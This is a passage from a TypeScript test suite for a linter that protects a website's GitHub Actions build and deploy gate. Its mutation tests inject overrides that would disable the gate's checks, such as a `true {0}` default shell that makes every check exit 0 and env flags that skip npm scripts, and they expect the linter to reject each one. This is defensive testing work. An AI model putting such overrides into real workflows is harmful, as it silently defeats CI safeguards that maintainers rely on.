      it("[S-311 N2-lint] mutant: a `defaults.run.shell` on the gate job or at workflow level is refused by the gate linter itself (GitHub runs every `run:` through it: `true {0}` makes the three checks exit 0)", () => {
        const { job, beforeUpload } = SPEC[file];
        const gateLint = (text: string) => lintWebsiteGate(file, text, job, { beforeUpload }).join("\n");
        for (const shell of ["true {0}", "bash {0}", "pwsh"]) {
          const onJob = mutate(file, (w) => { w.jobs[job].defaults = { run: { shell } }; });
          expect(gateLint(onJob), `job ${shell}`).toMatch(new RegExp(`job "${job}" sets .defaults\\.run\\.shell.`));
          expect(lint(file, onJob), `job ${shell} through lintWorkflow`).toMatch(/defaults\.run\.shell/);
          const onWorkflow = mutate(file, (w) => { w.defaults = { run: { shell } }; });
          expect(gateLint(onWorkflow), `workflow ${shell}`).toMatch(/the workflow sets .defaults\.run\.shell./);
          expect(lint(file, onWorkflow), `workflow ${shell} through lintWorkflow`).not.toBe("");
        }
        // only the shell is refused: a default working directory is not this rule's business
        expect(gateLint(mutate(file, (w) => { w.jobs[job].defaults = { run: { "working-directory": "website" } }; }))).not.toMatch(/defaults\.run\.shell/);
      });
      it("mutant: an env value switches the npm scripts or the history rule off (workflow, job or step level; any case)", () => {
        const job = SPEC[file].job;
        for (const key of ["npm_config_ignore_scripts", "NPM_CONFIG_IGNORE_SCRIPTS", "NODE_OPTIONS", "CI", "RECORD_HISTORY_OPTIONAL"]) {
          expect(lint(file, mutate(file, (w) => { w.env = { ...(w.env ?? {}), [key]: "true" }; })), `workflow ${key}`).toMatch(new RegExp(`the workflow sets .${key}.`));
          expect(lint(file, mutate(file, (w) => { w.jobs[job].env = { ...((w.jobs[job].env as object) ?? {}), [key]: "true" }; })), `job ${key}`).toMatch(new RegExp(`sets .${key}.`));
          expect(lint(file, mutate(file, (_w, _s, gate) => { gate("npx next build").env = { [key]: "true" }; })), `step ${key}`).toMatch(new RegExp(`sets .${key}.`));
        }
        // the site's own build variables stay allowed
        expect(lint(file, mutate(file, (w) => { w.jobs[job].env = { ...((w.jobs[job].env as object) ?? {}), SITE_BASE_PATH: "/spectravo" }; }))).toBe("");
      });
      it("mutant: the checkout is shallow or not there (R4 walks the whole history)", () => {
        const checkout = (steps: Step[]) => steps.find((s) => String(s.uses ?? "").startsWith("actions/checkout@"))!;
        expect(lint(file, mutate(file, (_w, steps) => { delete checkout(steps).with!["fetch-depth"]; }))).toMatch(/fetch-depth: 0/);
        expect(lint(file, mutate(file, (_w, steps) => { checkout(steps).with!["fetch-depth"] = 1; }))).toMatch(/fetch-depth: 0/);
        expect(lint(file, mutate(file, (_w, steps) => steps.splice(steps.indexOf(checkout(steps)), 1)))).toMatch(/no actions\/checkout/);
      });
      it("mutant: `npm ci` for the website is gone or comes after the checks", () => {
        const ci = (steps: Step[]) => steps.find((s) => /^npm ci/.test(String(s.run ?? "")))!;
        expect(lint(file, mutate(file, (_w, steps) => steps.splice(steps.indexOf(ci(steps)), 1)))).toMatch(/`npm ci` in website\/ before/);
        expect(lint(file, mutate(file, (_w, steps) => { const s = ci(steps); steps.splice(steps.indexOf(s), 1); steps.push(s); }))).toMatch(/`npm ci` in website\/ before/);
      });
    });
  }

  it("pages.yml: a check that runs AFTER upload-pages-artifact, or no upload step, is rejected (a failure must stop the upload)", () => {
    const upload = (steps: Step[]) => steps.find((s) => String(s.uses ?? "").startsWith("actions/upload-pages-artifact@"))!;
    const late = mutate(PAGES, (_w, steps, gate) => { const g = gate("npm run check:export"); steps.splice(steps.indexOf(g), 1); steps.splice(steps.indexOf(upload(steps)) + 1, 0, g); });
    expect(lint(PAGES, late)).toMatch(/BEFORE actions\/upload-pages-artifact/);
    expect(lint(PAGES, mutate(PAGES, (_w, steps) => steps.splice(steps.indexOf(upload(steps)), 1)))).toMatch(/no actions\/upload-pages-artifact/);
  });

  it("pages.yml: the upload comes right after the gate, and `npm run build` (the old, hook-based gate) is not a step", () => {
    const steps = (yaml.load(files[PAGES]) as Wf).jobs.build.steps;
    const names = steps.map((s) => s.run ?? s.uses);
    const last = names.findIndex((n) => n === "npm run check:export");
    expect(String(names[last + 1])).toMatch(/^actions\/upload-pages-artifact@/);
    expect(names).not.toContain("npm run build");
  });

  it("the linter is wired by the repo-relative path only: a bare `pages.yml` is not linted for the gate (it is, for the deploy job, as before)", () => {
    expect(lintWebsiteGate("x.yml", files[PAGES], "build", { beforeUpload: true })).toEqual([]);
    expect(lintWebsiteGate("x.yml", "name: x\non: push\njobs: {}\n", "build")).toEqual(["x.yml: has no job \"build\" (the website gate must run there)"]);
  });

  it("website/package.json: `build` runs the same three commands in one line, and there are no prebuild/postbuild hooks to rely on", () => {
    const pkg = JSON.parse(readRepoFile("website/package.json")) as { scripts: Record<string, string> };
    expect(pkg.scripts.build).toBe("node scripts/check-record.mjs && next build && node scripts/check-export.mjs");
    expect(pkg.scripts.prebuild).toBeUndefined();
    expect(pkg.scripts.postbuild).toBeUndefined();
    expect(pkg.scripts["check:record"]).toBe("node scripts/check-record.mjs");
    expect(pkg.scripts["check:export"]).toBe("node scripts/check-export.mjs");
  });
});
